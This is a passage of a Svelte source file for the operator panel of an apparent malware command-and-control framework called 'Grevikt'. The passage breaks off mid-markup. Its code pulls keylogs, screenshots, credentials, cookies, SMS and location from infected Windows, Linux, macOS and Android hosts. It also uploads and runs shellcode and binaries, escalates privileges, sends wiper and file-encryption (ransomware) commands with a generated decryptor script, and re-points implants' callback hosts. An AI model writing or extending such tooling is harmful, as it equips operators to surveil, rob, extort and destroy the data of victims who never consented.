        triggerFeedback = { ...triggerFeedback, [cmd]: true }
        setTimeout(() => { triggerFeedback = { ...triggerFeedback, [cmd]: false } }, 2000)
      }
    } catch {}
  }

  async function exfilByPath() {
    if (!selectedSid || !exfilPathInput.trim()) return
    await triggerCmd('file_exfil_path', exfilPathInput.trim())
    exfilPathInput = ''
  }

  function _apply() {
    const visible = sessionFilter ? _cachedAll.filter(f => f.session === sessionFilter) : _cachedAll
    screenshotFiles = visible.filter(f => ['SCREENSHOT','WEBCAM','CLIPBOARD_IMG'].includes(f.tag))
    keylogFiles     = visible.filter(f => f.tag === 'KEYLOG')
    clipboardFiles  = visible.filter(f => ['CLIPBOARD','CLIPBOARD_IMG'].includes(f.tag))
    reconFiles      = visible.filter(f => f.tag === 'RECON')
    audioFiles      = visible.filter(f => f.tag === 'AUDIO')
    smsFiles        = visible.filter(f => f.tag === 'SMS')
    locationFiles   = visible.filter(f => f.tag === 'LOCATION')
    debugFiles      = visible.filter(f => f.tag === 'DEBUG')
    fileExfilFiles  = visible.filter(f => f.tag === 'FILE')
    credFiles       = visible.filter(f => f.tag === 'CREDS')
    cookieFiles     = visible.filter(f => f.tag === 'COOKIES')
    allFiles        = visible
    const sessMap = {}
    for (const f of _cachedAll) {
      if (!sessMap[f.session]) {
        const idx = (f.session || '').indexOf('_')
        const label = idx > -1
          ? `${f.session.slice(idx + 1)} @ ${f.session.slice(0, idx)}`
          : (f.session || '')
        sessMap[f.session] = { folder: f.session, label, file_count: 0 }
      }
      sessMap[f.session].file_count++
    }
    exfilSessions = Object.values(sessMap).sort((a, b) => (a.folder || '').localeCompare(b.folder || ''))
    if (c2SubTab === 'KEYLOG') loadKeylogMerged(keylogFiles)
  }

  async function refreshExfilLists() {
    await deltaSync(_uid())
    _cachedAll = await getAllCachedExfil(_uid())
    _apply()
  }

  async function loadArchives() {
    try {
      const r = await api('/api/exfil/archives')
      if (r.ok) { exfilArchives = await r.json(); archivesLoaded = true }
    } catch {}
  }

  async function downloadArchive(a) {
    // presigned_url starting with / means local storage — use ticket flow
    if (a.presigned_url && !a.presigned_url.startsWith('/')) {
      window.open(a.presigned_url, '_blank', 'noreferrer')
      return
    }
    try {
      const r = await api(`/api/admin/archive/ticket/${a.id}`)
      if (!r.ok) throw new Error('ticket request failed')
      const { ticket } = await r.json()
      window.open(`/api/admin/archive/dl/${ticket}`, '_blank', 'noreferrer')
    } catch (e) {
      alert('Download failed: ' + e.message)
    }
  }

  async function triggerArchiveNow() {
    if (archivingNow) return
    archivingNow = true
    try {
      await api('/api/exfil/archive-now', { method: 'POST' })
      setTimeout(loadArchives, 3000)
    } catch {}
    archivingNow = false
  }

  async function loadKeylogMerged(files) {
    if (!files.length) { keylogMerged = ''; return }
    keylogLoading = true
    try {
      const sorted = [...files].sort((a, b) => b.filename.localeCompare(a.filename))
      const parts = await Promise.all(sorted.map(f => api(`/api/exfil/file/${f.rel_path}`).then(r => r.text()).catch(() => '')))
      keylogMerged = parts.join('')
    } finally { keylogLoading = false }
  }

  async function toggleFileExpand(f) {
    const key = f.rel_path || f.filename
    if (expandedFiles[key]) {
      expandedFiles = { ...expandedFiles, [key]: false }
    } else {
      if (!fileContents[key]) {
        try {
          const res = await api(`/api/exfil/file/${f.rel_path || f.filename}`)
          fileContents[key] = await res.text()
        } catch (e) { fileContents[key] = `[error: ${e.message}]` }
      }
      expandedFiles = { ...expandedFiles, [key]: true }
    }
  }

  async function deleteFile(relPath) {
    try {
      const encoded = relPath.split('/').map(encodeURIComponent).join('/')
      await api(`/api/exfil/file/${encoded}`, { method: 'DELETE' })
      removeExfilItem(_uid(), relPath)
      _cachedAll = _cachedAll.filter(f => f.rel_path !== relPath)
      _apply()
    } catch {}
  }

  async function refreshPayloadList() {
    try {
      const r = await api('/api/payload/list')
      if (r.ok) payloadFiles = await r.json()
    } catch {}
  }

  async function uploadPayload(event) {
    const file = event.target.files?.[0]
    if (!file) return
    payloadUploading = true; payloadUploadMsg = ''
    try {
      const fd = new FormData(); fd.append('file', file)
      const r = await api('/api/payload/upload', { method: 'POST', body: fd })
      if (r.ok) {
        const d = await r.json()
        payloadUploadMsg = `OK: ${d.filename} (${formatBytes(d.size)})`
        await refreshPayloadList()
      } else { payloadUploadMsg = 'upload failed' }
    } catch (e) { payloadUploadMsg = `error: ${e.message}` }
    finally { payloadUploading = false; event.target.value = '' }
  }

  async function deletePayload(filename) {
    try {
      await api(`/api/payload/${encodeURIComponent(filename)}`, { method: 'DELETE' })
      await refreshPayloadList()
    } catch {}
  }

  async function executeLoad() {
    if (!selectedSid || !loadFile || loadRunning) return
    loadRunning = true
    loadStatus = `Uploading ${loadType}...`
    try {
      const fd = new FormData()
      fd.append('payload_file', loadFile)
      fd.append('loader_type', loadType)
      fd.append('args', loadArgs)
      const resp = await fetch(`/api/sessions/${encodeURIComponent(selectedSid)}/load`, {
        method: 'POST',
        body: fd,
      })
      if (!resp.ok) throw new Error(await resp.text())
      const result = await resp.json()
      loadStatus = `Sent ${formatBytes(result.size)} ${result.type} — output appears below`
    } catch (e) {
      loadStatus = `Error: ${e.message}`
    } finally {
      loadRunning = false
    }
  }

  function handleLoadFile(event) {
    const files = event.target.files
    if (files && files.length > 0) loadFile = files[0]
  }

  const loaderAcceptMap = {
    bof: '.o,.obj,.bin',
    pe: '.exe,.dll',
    shellcode: '.bin,.raw,.sc',
    dotnet: '.exe,.dll',
  }

  function toggleAutoRefresh() {
    autoRefreshScreenshots = !autoRefreshScreenshots
    if (autoRefreshScreenshots) { autoRefreshTimer = setInterval(() => refreshExfilLists(), 5000) }
    else { if (autoRefreshTimer) { clearInterval(autoRefreshTimer); autoRefreshTimer = null } }
  }

  function sessionPlatform(sid) {
    if (!sid) return 'windows'
    const sess = $sessions.find(s => s.id === sid)
    const os = sess?.os || ''
    if (os === 'android') return 'android'
    if (os === 'linux') return 'linux'
    if (os === 'macos') return 'macos'
    if (os === 'windows') return 'windows'
    if (sid.endsWith('_android')) return 'android'
    // Shell-only sessions carry no OS ident. Do not label them Windows.
    return 'unknown'
  }

  $: currentPlatform = sessionPlatform(selectedSid)
  $: isSelectedOnline = selectedSid ? ($sessions.find(s => s.id === selectedSid)?.active !== false) : false
  $: selectedSession = selectedSid ? $sessions.find(s => s.id === selectedSid) : null
  $: tabBadges = selectedSid ? {
    SCREENSHOTS: screenshotFiles.length,
    KEYLOG: keylogFiles.length,
    CLIPBOARD: clipboardFiles.length,
    RECON: reconFiles.length,
    AUDIO: audioFiles.length,
    SMS: smsFiles.length,
    LOCATION: locationFiles.length,
    FILES: fileExfilFiles.length,
    CREDS: credFiles.length + cookieFiles.length,
    PROCESSES: procList.length,
  } : {}
  $: groupedSessions = sessionGroupBy === 'os'
    ? Object.entries($visibleSessions.reduce((acc, s) => {
        const g = s.os || 'unknown'; if (!acc[g]) acc[g] = []; acc[g].push(s); return acc
      }, {}))
    : [['all', $visibleSessions]]

  async function globalSearch() {
    if (!globalSearchQ.trim()) { globalSearchResults = { sessions: [], loot: [], exfil: [] }; return }
    globalSearching = true
    const q = globalSearchQ.trim().toLowerCase()
    try {
      const [lootR, exfilR] = await Promise.all([
        api('/api/loot').then(r => r.ok ? r.json() : []).catch(() => []),
        api('/api/exfil/list').then(r => r.ok ? r.json() : []).catch(() => []),
      ])
      globalSearchResults = {
        sessions: $sessions.filter(s =>
          s.id.toLowerCase().includes(q) || (s.addr || '').toLowerCase().includes(q) || (s.os || '').toLowerCase().includes(q)
        ).slice(0, 20),
        loot: (Array.isArray(lootR) ? lootR : lootR.loot || []).filter(l =>
          JSON.stringify(l).toLowerCase().includes(q)
        ).slice(0, 20),
        exfil: (Array.isArray(exfilR) ? exfilR : []).filter(f =>
          (f.filename || '').toLowerCase().includes(q) || (f.session || '').toLowerCase().includes(q) || (f.tag || '').toLowerCase().includes(q)
        ).slice(0, 20),
      }
    } catch {}
    globalSearching = false
  }

  function saveFilterPreset() {
    if (!filterPresetName.trim()) return
    const preset = { name: filterPresetName.trim(), groupBy: sessionGroupBy }
    filterPresets = [...filterPresets.filter(p => p.name !== preset.name), preset]
    try { localStorage.setItem('grvkt_sess_presets', JSON.stringify(filterPresets)) } catch {}
    filterPresetName = ''
  }
  function loadFilterPreset(p) {
    sessionGroupBy = p.groupBy || 'none'
  }
  function deleteFilterPreset(name) {
    filterPresets = filterPresets.filter(p => p.name !== name)
    try { localStorage.setItem('grvkt_sess_presets', JSON.stringify(filterPresets)) } catch {}
  }

  let wiperConfirm = false
  let wiperSending = false

  let encryptPath = ''
  let encryptSending = false
  let encryptLastKey = null
  let encryptKeys = []
  let encryptKeysLoading = false

  function downloadDecryptScript(keyHex, target) {
    const script = `#!/usr/bin/env python3
"""
Grevikt decrypt.py — generated automatically
Target : ${target || 'unknown'}
Key    : ${keyHex}

File format (per encrypted file):
  [4]  magic "GRVK"
  [4]  original size (little-endian uint32)
  [16] AES-256-CBC IV
  [N]  ciphertext (PKCS7 padded)

Requires: pip install cryptography
  or:     pip install pycryptodome
"""

import sys
import os
import struct

KEY_HEX = "${keyHex}"
KEY     = bytes.fromhex(KEY_HEX)

# ── AES backend (try cryptography, fall back to pycryptodome) ──
try:
    from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
    from cryptography.hazmat.backends import default_backend

    def aes_decrypt(key, iv, ciphertext):
        cipher = Cipher(algorithms.AES(key), modes.CBC(iv), backend=default_backend())
        dec = cipher.decryptor()
        return dec.update(ciphertext) + dec.finalize()

except ImportError:
    try:
        from Crypto.Cipher import AES

        def aes_decrypt(key, iv, ciphertext):
            return AES.new(key, AES.MODE_CBC, iv).decrypt(ciphertext)

    except ImportError:
        print("ERROR: no AES library found.")
        print("Install one:  pip install cryptography")
        print("         or:  pip install pycryptodome")
        sys.exit(1)


MAGIC = b"GRVK"

def decrypt_file(path, out_path=None):
    with open(path, "rb") as f:
        data = f.read()

    if data[:4] != MAGIC:
        print(f"  skip  {path}  (not encrypted or already decrypted)")
        return False

    orig_size = struct.unpack_from("<I", data, 4)[0]
    iv        = data[8:24]
    ciphertext = data[24:]

    plaintext = aes_decrypt(KEY, iv, ciphertext)

    # strip PKCS7 padding
    pad_len = plaintext[-1]
    if 1 <= pad_len <= 16:
        plaintext = plaintext[:orig_size]

    dest = out_path or path
    with open(dest, "wb") as f:
        f.write(plaintext)

    print(f"  ok    {path}" + (f"  ->  {dest}" if out_path else ""))
    return True


def process(path, in_place=True):
    if os.path.isfile(path):
        if in_place:
            decrypt_file(path)
        else:
            out = path + ".dec"
            decrypt_file(path, out)
    elif os.path.isdir(path):
        count = 0
        for root, _, files in os.walk(path):
            for name in files:
                fp = os.path.join(root, name)
                if in_place:
                    if decrypt_file(fp):
                        count += 1
                else:
                    out = fp + ".dec"
                    if decrypt_file(fp, out):
                        count += 1
        print(f"\\ndecrypted {count} file(s) in {path}")
    else:
        print(f"ERROR: path not found: {path}")
        sys.exit(1)


if __name__ == "__main__":
    import argparse
    p = argparse.ArgumentParser(description="Grevikt AES-256-CBC file decryptor")
    p.add_argument("path", help="File or directory to decrypt")
    p.add_argument("--copy", action="store_true",
                   help="Write decrypted output to <file>.dec instead of overwriting in place")
    args = p.parse_args()
    process(args.path, in_place=not args.copy)
`
    const blob = new Blob([script], { type: 'text/plain' })
    const url  = URL.createObjectURL(blob)
    const a    = document.createElement('a')
    a.href     = url
    a.download = 'decrypt.py'
    a.click()
    URL.revokeObjectURL(url)
  }

  async function sendWiper() {
    if (!selectedSid || !wiperConfirm) return
    wiperSending = true
    try {
      await triggerCmd('wiper')
    } finally {
      wiperSending = false
      wiperConfirm = false
    }
  }

  async function sendEncrypt() {
    if (!selectedSid || !encryptPath.trim()) return
    encryptSending = true
    encryptLastKey = null
    try {
      const r = await api(`/api/sessions/${selectedSid}/command`, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ cmd: 'encrypt', arg: encryptPath.trim() })
      })
      if (r.ok) {
        const d = await r.json()
        if (d.encrypt_key) {
          encryptLastKey = { key: d.encrypt_key, target: encryptPath.trim() }
        }
        triggerFeedback = { ...triggerFeedback, encrypt: true }
        setTimeout(() => { triggerFeedback = { ...triggerFeedback, encrypt: false } }, 2000)
        await loadEncryptKeys()
      }
    } catch {}
    finally { encryptSending = false }
  }

  async function loadEncryptKeys() {
    if (!selectedSid) return
    encryptKeysLoading = true
    try {
      const r = await api(`/api/sessions/${selectedSid}/encrypt_keys`)
      if (r.ok) encryptKeys = await r.json()
    } catch {}
    finally { encryptKeysLoading = false }
  }

  function copyKey(key) {
    navigator.clipboard.writeText(key)
  }

  async function loadSessionMeta(sid) {
    if (!sid) return
    try {
      const [tags, notes, lock, queueRes, capsRes] = await Promise.all([
        api(`/api/sessions/${sid}/tags`).then(r => r.ok ? r.json() : []),
        api(`/api/sessions/${sid}/notes`).then(r => r.ok ? r.json() : []),
        api(`/api/sessions/${sid}/lock`).then(r => r.ok ? r.json() : { locked: false }),
        api(`/api/sessions/${sid}/queue`).then(r => r.ok ? r.json() : { queue: [] }),
        api(`/api/sessions/${sid}/capabilities`).then(r => r.ok ? r.json() : { capabilities: [] }).catch(() => ({ capabilities: [] })),
      ])
      selTags = tags
      selNotes = notes
      selLock = lock
      queueItems = queueRes.queue || []
      sessionTags = { ...sessionTags, [sid]: tags }
      if (lock && lock.locked_at) sessionLocks = { ...sessionLocks, [sid]: lock }
      else { const { [sid]: _, ...rest } = sessionLocks; sessionLocks = rest }
      selCaps = new Set(capsRes.capabilities || [])
      sessionModules = capsRes.modules || {}
    } catch {}
  }

  async function addTag() {
    if (!selectedSid || !newTagInput.trim()) return
    await api(`/api/sessions/${selectedSid}/tags`, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ tag: newTagInput.trim() })
    })
    newTagInput = ''
    await loadSessionMeta(selectedSid)
  }

  async function removeTag(tag) {
    if (!selectedSid) return
    await api(`/api/sessions/${selectedSid}/tags/${encodeURIComponent(tag)}`, { method: 'DELETE' })
    await loadSessionMeta(selectedSid)
  }

  async function addNote() {
    if (!selectedSid || !newNoteInput.trim()) return
    await api(`/api/sessions/${selectedSid}/notes`, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ text: newNoteInput.trim() })
    })
    newNoteInput = ''
    await loadSessionMeta(selectedSid)
  }

  async function deleteNote(noteId) {
    if (!selectedSid) return
    await api(`/api/sessions/${selectedSid}/notes/${noteId}`, { method: 'DELETE' })
    await loadSessionMeta(selectedSid)
  }

  async function toggleLock() {
    if (!selectedSid) return
    if (selLock && selLock.locked_at) {
      await api(`/api/sessions/${selectedSid}/lock`, { method: 'DELETE' })
    } else {
      await api(`/api/sessions/${selectedSid}/lock`, { method: 'POST' })
    }
    await loadSessionMeta(selectedSid)
  }

  $: lockedByOther = selLock && selLock.locked_at && selLock.user_id && $authUser && selLock.user_id !== $authUser.id && !['operator','admin','owner'].includes($authUser.role)
  $: lockOwnerName = selLock?.username || 'operator'

  let patchExpanded = false
  let patchSleep = ''
  let patchJitter = ''
  let patchHost = ''
  let patchPort = ''
  let patchSending = false
  let patchStatus = null

  async function sendPatch() {
    if (!selectedSid || patchSending) return
    const body = {}
    if (patchSleep) body.sleep = parseInt(patchSleep)
    if (patchJitter !== '') body.jitter = parseInt(patchJitter)
    if (patchHost) body.host = patchHost.trim()
    if (patchPort) body.port = parseInt(patchPort)
    if (!Object.keys(body).length) return
    patchSending = true
    patchStatus = null
    try {
      const r = await api(`/api/sessions/${selectedSid}/patch`, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(body)
      })
      if (r.ok) {
        const d = await r.json()
        patchStatus = { ok: true, msg: `Patched: ${d.patched.join(', ')}` }
      } else {
        const t = await r.text()
        patchStatus = { ok: false, msg: t }
      }
    } catch (e) {
      patchStatus = { ok: false, msg: e.message }
    } finally { patchSending = false }
  }

  let upgradeExpanded = false
  let upgradeBuilds = []
  let upgradeSelectedBuild = ''
  let upgradeSending = false
  let upgradeStatus = null

  async function loadUpgradeBuilds() {
    try {
      const r = await api('/api/builds')
      if (r.ok) {
        const d = await r.json()
        upgradeBuilds = d.builds || []
      }
    } catch {}
  }

  async function sendUpgrade() {
    if (!selectedSid || !upgradeSelectedBuild || upgradeSending) return
    upgradeSending = true
    upgradeStatus = null
    try {
      const r = await api(`/api/sessions/${selectedSid}/upgrade`, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ build_id: upgradeSelectedBuild })
      })
      if (r.ok) {
        const d = await r.json()
        upgradeStatus = { ok: true, msg: `Pushed ${d.binary} (${formatBytes(d.size)})` }
      } else {
        const t = await r.text()
        upgradeStatus = { ok: false, msg: t }
      }
    } catch (e) {
      upgradeStatus = { ok: false, msg: e.message }
    } finally { upgradeSending = false }
  }

  import C2A11y from '../components/c2/C2A11y.svelte'
  import C2Accounts from '../components/c2/C2Accounts.svelte'
  import C2Apps from '../components/c2/C2Apps.svelte'
  import C2Archives from '../components/c2/C2Archives.svelte'
  import C2Audio from '../components/c2/C2Audio.svelte'
  import C2Camera from '../components/c2/C2Camera.svelte'
  import C2Clipboard from '../components/c2/C2Clipboard.svelte'
  import C2Creds from '../components/c2/C2Creds.svelte'
  import C2Debug from '../components/c2/C2Debug.svelte'
  import C2Destruct from '../components/c2/C2Destruct.svelte'
  import C2Dormant from '../components/c2/C2Dormant.svelte'
  import C2Exfil from '../components/c2/C2Exfil.svelte'
  import C2Feed from '../components/c2/C2Feed.svelte'
  import C2Files from '../components/c2/C2Files.svelte'
  import C2Filesbrowser from '../components/c2/C2Filesbrowser.svelte'
  import C2Keylog from '../components/c2/C2Keylog.svelte'
  import C2Lintools from '../components/c2/C2Lintools.svelte'
  import C2Load from '../components/c2/C2Load.svelte'
  import C2Location from '../components/c2/C2Location.svelte'
  import C2Miner from '../components/c2/C2Miner.svelte'
  import C2Msg from '../components/c2/C2Msg.svelte'
  import C2Overview from '../components/c2/C2Overview.svelte'
  import C2Payload from '../components/c2/C2Payload.svelte'
  import C2Processes from '../components/c2/C2Processes.svelte'
  import C2Recon from '../components/c2/C2Recon.svelte'
  import C2Remote from '../components/c2/C2Remote.svelte'
  import C2Screenshots from '../components/c2/C2Screenshots.svelte'
  import C2Shell from '../components/c2/C2Shell.svelte'
  import C2Sms from '../components/c2/C2Sms.svelte'
  import C2Toast from '../components/c2/C2Toast.svelte'
</script>

<div class="c2-layout">

  <aside class="sessions-sidebar" style="width:{sessWidth}px">
    <div class="panel-head">
      <span class="panel-title">SESSIONS</span>
      <span class="badge">{$visibleSessions.filter(s => s.active !== false).length}</span>
      {#if $visibleSessions.filter(s => s.active === false).length > 0}
        {@const offlineCount = $visibleSessions.filter(s => s.active === false).length}
        <button class="clear-inactive-btn" on:click={clearInactiveSessions}
          title="Delete all inactive sessions">{offlineCount} offline — clear</button>
      {/if}
      <select class="group-select" bind:value={sessionGroupBy} title="Group sessions">
        <option value="none">No group</option>
        <option value="os">By OS</option>
      </select>
      <button class="preset-toggle-btn" class:active={showPresets} on:click={() => showPresets = !showPresets} title="Saved filter views">⊞</button>
      {#if $onlineOperators.length > 0}
      <div class="operators-presence" title={$onlineOperators.map(o => o.username).join(', ')}>
        {#each $onlineOperators.slice(0, 3) as op}
          <span class="op-dot" title={op.username}>{op.username?.[0]?.toUpperCase() || '?'}</span>
        {/each}
        {#if $onlineOperators.length > 3}
          <span class="op-dot op-dot-more">+{$onlineOperators.length - 3}</span>
        {/if}
      </div>
      {/if}
    </div>

    <OpsPanel />

    {#if showPresets}
    <div class="preset-bar">
      {#each filterPresets as p}
        <button class="preset-chip" on:click={() => loadFilterPreset(p)} title="Load preset">{p.name}</button>
        <button class="preset-chip-del" on:click={() => deleteFilterPreset(p.name)} title="Delete">×</button>
      {/each}
      <input class="preset-name-input" type="text" bind:value={filterPresetName} placeholder="Save current as…"
        on:keydown={e => e.key === 'Enter' && saveFilterPreset()} />
      <button class="tbtn" style="font-size:0.58rem;padding:1px 5px" on:click={saveFilterPreset}
        disabled={!filterPresetName.trim()}>Save</button>
    </div>
    {/if}

    <div class="session-list">
      {#if $visibleSessions.length === 0}
        <div class="empty-msg padded">Waiting for sessions…</div>
      {:else}
        {#each groupedSessions as [groupName, groupSessions]}
          {#if sessionGroupBy !== 'none' && groupSessions.length}
            <div class="os-group-header">{groupName}</div>
          {/if}
          {#each groupSessions as s (s.id)}
          {@const isOnline = s.active !== false}
          <div class="session-item" class:selected={selectedSid === s.id} class:sess-offline={!isOnline}
            on:click={() => selectSession(s.id)} role="button" tabindex="0"
            on:keypress={e => e.key==='Enter' && selectSession(s.id)}>
            <div class="sess-top">
              <span class="sess-dot" class:sess-dot-online={isOnline} class:sess-dot-offline={!isOnline}></span>
              <span class="sess-label">{sessionLabel(s)}</span>
              <span class="sess-via" class:via-android={sessionPlatform(s.id)==='android'} class:via-linux={sessionPlatform(s.id)==='linux'} class:via-shell={sessionPlatform(s.id)==='windows'} class:via-macos={sessionPlatform(s.id)==='macos'} class:via-unknown={sessionPlatform(s.id)==='unknown'}>
                {sessionPlatform(s.id)}
              </span>
              {#if s.spoke_id}
                <span class="spoke-badge" title="Spoke: {s.spoke_id}">{s.spoke_id}</span>
              {/if}
              {#if s.parent_session_id}
                <span class="p2p-badge" title="via {s.parent_session_id}">P2P</span>
              {/if}
              {#if !isOnline}
                <span class="sess-status-badge">offline</span>
                <button class="sess-dismiss" title="Remove session"
                  on:click|stopPropagation={() => dismissSession(s.id)}>×</button>
              {/if}
            </div>
            <div class="sess-bottom">
              <span class="sess-addr">{s.addr}</span>
              {#if sessionLocks[s.id]}<span class="sess-lock-icon" title="Locked by {sessionLocks[s.id].username || 'operator'}">L</span>{/if}
              <span class="sess-age">{relativeTime(s.last_seen || s.connected_at)}</span>
            </div>
            {#if sessionTags[s.id]?.length}
              <div class="sess-tags-row">
                {#each sessionTags[s.id].slice(0, 4) as tag}
                  <span class="sess-tag-chip">{tag}</span>
                {/each}
                {#if sessionTags[s.id].length > 4}
                  <span class="sess-tag-chip">+{sessionTags[s.id].length - 4}</span>
                {/if}
              </div>
            {/if}
            <div class="sess-quick-btns" on:click|stopPropagation>
              <button class="sess-quick-btn" disabled={!isOnline} title="Screenshot"
                on:click={() => { selectSession(s.id); triggerCmd('screenshot'); c2SubTab = 'SCREENSHOTS' }}>SS</button>
              <button class="sess-quick-btn" disabled={!isOnline} title="Recon"
                on:click={() => { selectSession(s.id); triggerCmd('recon'); c2SubTab = 'RECON' }}>RC</button>
              <button class="sess-quick-btn" disabled={!isOnline} title="Shell"
                on:click={() => { selectSession(s.id); requestShell() }}>SH</button>
              <button class="sess-quick-btn" disabled={!isOnline} title="Credentials"
                on:click={() => { selectSession(s.id); triggerCmd('credentials'); c2SubTab = 'CREDS' }}>CR</button>
            </div>
          </div>
          {/each}
        {/each}
      {/if}
    </div>

    {#if exfilSessions.length > 0}
    <div class="sess-filter">
      <div class="qcmd-title">FILTER BY SESSION</div>
      <button class="filter-sess-btn" class:active={sessionFilter===''}
        on:click={() => { sessionFilter=''; selectedSid = null; _apply() }}>ALL</button>
      {#each exfilSessions as s}
        <button class="filter-sess-btn" class:active={sessionFilter===s.folder}
          on:click={() => { sessionFilter=s.folder; selectedSid=s.folder; c2SubTab='FEED'; loadSessionMeta(s.folder); _apply() }}>
          {s.label} <span class="badge">{s.file_count}</span>
        </button>
      {/each}
    </div>
    {/if}
  </aside>

  <div class="c2-drag-handle" class:dragging={sessResizing} on:mousedown={startSessResize} role="separator" aria-orientation="vertical" title="Drag to resize"></div>

  <div class="c2-main">
    <div class="subtab-bar">
      {#each (currentPlatform === 'android'
        ? ['OVERVIEW','FEED','SCREENSHOTS','CAMERA','RECON','AUDIO','KEYLOG','SMS','LOCATION','ACCOUNTS','APPS','FILES','EXFIL','MSG','A11Y','DORMANT','DESTRUCT','SHELL','DEBUG','ARCHIVES']
        : currentPlatform === 'linux'
          ? ['OVERVIEW','FEED','SCREENSHOTS','KEYLOG','CLIPBOARD','RECON','AUDIO','CREDS','FILES','EXFIL','PAYLOAD','LOAD','REMOTE','DESTRUCT','PROCESSES','FILESBROWSER','MINER','LINTOOLS','SHELL','ARCHIVES']
          : currentPlatform === 'macos'
            ? ['OVERVIEW','FEED','SCREENSHOTS','KEYLOG','CLIPBOARD','RECON','CREDS','FILES','EXFIL','PAYLOAD','LOAD','REMOTE','DESTRUCT','PROCESSES','FILESBROWSER','MINER','SHELL','ARCHIVES']
            : ['OVERVIEW','FEED','SCREENSHOTS','KEYLOG','CLIPBOARD','RECON','AUDIO','CREDS','FILES','EXFIL','PAYLOAD','LOAD','REMOTE','TOAST','DESTRUCT','PROCESSES','FILESBROWSER','MINER','SHELL','ARCHIVES']
      ) as t}
        <button class="stab" class:active={c2SubTab === t} class:cap-missing={!tabEnabled(t)}
          title={!tabEnabled(t) ? 'Not enabled in this build' : undefined}
          on:click={() => {
            c2SubTab = t
            if (t === 'KEYLOG') loadKeylogMerged(keylogFiles)
            if (t === 'PAYLOAD') refreshPayloadList()
            if (t === 'DESTRUCT') loadEncryptKeys()
            if (t === 'PROCESSES') { procList = []; procLoading = false; procFilter = '' }
            if (t === 'FILESBROWSER') { fsEntries = []; fsLoading = false; fsHistory = []; fsReadResults = [] }
            if (t === 'MINER') { minerStat = null }
            if (t === 'ARCHIVES') loadArchives()
          }}>{t}{#if tabBadges[t]}<span class="stab-badge">{tabBadges[t]}</span>{/if}{#if !tabEnabled(t)}<span class="cap-warn-badge">!</span>{/if}</button>
      {/each}
    </div>

    {#if selectedSid && !isSelectedOnline}
    <div class="offline-banner">Session offline — data is read-only</div>
    {/if}

    {#if selectedSid}
    <div class="sess-detail-strip">
      <div class="detail-tags">
        {#each selTags as tag}
          <span class="detail-tag-chip">
            {tag}
            <button class="tag-x" on:click={() => removeTag(tag)}>x</button>
          </span>
        {/each}
        <input class="tag-add-input" type="text" bind:value={newTagInput}
          placeholder="+ tag" on:keydown={e => e.key === 'Enter' && addTag()} />
      </div>
      <div class="detail-actions">
        {#if currentPlatform === 'windows'}
        <button class="tbtn detail-btn elevate-btn" disabled={!selectedSid || lockedByOther || !isSelectedOnline}
          on:click={() => triggerCmd('elevate')}
          title="Spawns a new elevated process. A new admin session will appear in the sidebar.">
          UAC Elevate
        </button>
        {#if triggerFeedback['elevate']}<span class="ok-badge" style="font-size:0.65rem">new admin session incoming</span>{/if}
        {/if}
        {#if currentPlatform === 'linux'}
        <button class="tbtn detail-btn elevate-btn" disabled={!selectedSid || lockedByOther || !isSelectedOnline}
          on:click={() => triggerCmd('elevate')}
          title="Re-launches via pkexec. Triggers a polkit auth dialog on the target. A new root session will appear in the sidebar.">
          Elevate (pkexec)
        </button>
        {#if triggerFeedback['elevate']}<span class="ok-badge" style="font-size:0.65rem">polkit dialog triggered</span>{/if}
        {/if}
        <button class="tbtn detail-btn" class:tbtn-active={notesExpanded} on:click={() => { notesExpanded = !notesExpanded; if (notesExpanded) { patchExpanded = false; upgradeExpanded = false; queueExpanded = false } }}>
          Notes {selNotes.length ? `(${selNotes.length})` : ''}
        </button>
        <button class="tbtn detail-btn patch-btn" class:tbtn-active={patchExpanded} disabled={lockedByOther || !isSelectedOnline}
          on:click={() => { patchExpanded = !patchExpanded; if (patchExpanded) { notesExpanded = false; upgradeExpanded = false; queueExpanded = false } }}>
          Patch
        </button>
        <button class="tbtn detail-btn" class:tbtn-active={upgradeExpanded} disabled={lockedByOther || !isSelectedOnline}
          on:click={() => { upgradeExpanded = !upgradeExpanded; if (upgradeExpanded) { notesExpanded = false; patchExpanded = false; queueExpanded = false; loadUpgradeBuilds() } }}>
          Upgrade
        </button>
        <button class="tbtn detail-btn" class:tbtn-active={queueExpanded}
          on:click={() => { queueExpanded = !queueExpanded; if (queueExpanded) { notesExpanded = false; patchExpanded = false; upgradeExpanded = false; loadQueue(selectedSid) } }}>
          Queue {queueItems.length ? `(${queueItems.length})` : ''}
        </button>
        <button class="tbtn detail-btn" class:lock-active={selLock?.locked_at} on:click={toggleLock}>
          {selLock?.locked_at ? `Locked (${selLock.username || '?'})` : 'Lock'}
        </button>
        <button class="tbtn detail-btn sid-copy-btn" title="Copy session UUID" on:click={() => { navigator.clipboard.writeText(selectedSid); sidCopied = true; setTimeout(() => sidCopied = false, 1500) }}>
          {sidCopied ? 'Copied!' : selectedSid.substring(0, 8) + '…'}
        </button>
      </div>
    </div>

    {#if notesExpanded}
    <div class="notes-panel">
      <div class="notes-list">
        {#each selNotes as n}
          <div class="note-item">
            <span class="note-user">{n.username || n.user_id?.substring(0, 8)}</span>
            <span class="note-text">{n.text}</span>
            <span class="note-ts">{fmtTs(n.created_at)}</span>
            <button class="del-btn-sm" on:click={() => deleteNote(n.id)}>x</button>
          </div>
        {/each}
        {#if selNotes.length === 0}
          <span class="note-empty">No notes yet</span>
        {/if}
      </div>
      <div class="note-add-row">
        <input class="note-input" type="text" bind:value={newNoteInput}
          placeholder="Add a note..." on:keydown={e => e.key === 'Enter' && addNote()} />
        <button class="tbtn" on:click={addNote} disabled={!newNoteInput.trim()}>Add</button>
      </div>
    </div>
    {/if}

    {#if queueExpanded}
    <div class="queue-panel">
      <div class="queue-header">
        <span class="queue-title">COMMAND QUEUE</span>
        <span class="queue-hint">Commands sent to this session before its next check-in</span>
        {#if queueItems.length > 0}
          <button class="tbtn tbtn-warn queue-clear-btn" on:click={clearQueue}>Clear All</button>
        {/if}
      </div>
      {#if queueItems.length === 0}
        <div class="queue-empty">No pending commands — queue is empty</div>
      {:else}
        <div class="queue-list">
          {#each queueItems as item, i}
            <div class="queue-item">
              <span class="queue-idx">#{i + 1}</span>
              <code class="queue-cmd">{item}</code>
